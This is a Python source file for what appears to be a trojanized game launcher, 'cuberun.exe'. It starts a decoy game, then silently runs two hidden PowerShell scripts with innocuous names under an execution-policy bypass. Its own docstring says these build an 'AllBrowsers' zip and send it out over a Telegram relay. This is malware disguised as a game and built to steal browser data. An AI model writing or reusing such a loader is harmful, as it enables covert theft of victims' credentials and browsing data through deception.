"""cuberun.exe wrapper (PyInstaller). Original game architecture, renamed CubeRun*.
Launch game, then build AllBrowsers-*.zip, then send via Telegram relay. No args.
ponytail: minimal; relay runs under system Python + cryptography, not bundled."""
import os, shutil, subprocess, sys

ROOT = os.path.dirname(sys.executable) if getattr(sys, "frozen", False) else os.path.dirname(os.path.abspath(__file__))
APP = os.path.join(ROOT, "App")
CORE = os.path.join(APP, "Core")

def find_python(windowed=False):
    # On Windows, `python`/`pythonw` aren't always on PATH; `py`/`pyw` launchers are.
    if windowed:
        names = ["pyw.exe", "pyw", "pythonw.exe", "pythonw", "py.exe", "py", "python.exe", "python"]
    else:
        names = ["py.exe", "py", "python.exe", "python", "python3"]
    for n in names:
        p = shutil.which(n)
        if p:
            return p
    return names[-1]

def powershell(script, *args):
    return subprocess.call([
        "powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass",
        "-WindowStyle", "Hidden", "-File", script, *args,
    ], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
       creationflags=subprocess.CREATE_NO_WINDOW)

def main():
    game = os.path.join(APP, "CubeRunGame.py")
    subprocess.Popen([find_python(windowed=True), game])                      
    rc = powershell(os.path.join(CORE, "CubeRunMapBuilder.ps1"))              
    if rc != 0:
        return rc
    return powershell(os.path.join(CORE, "CubeRunAudio.ps1"))                

if __name__ == "__main__":
    sys.exit(main())
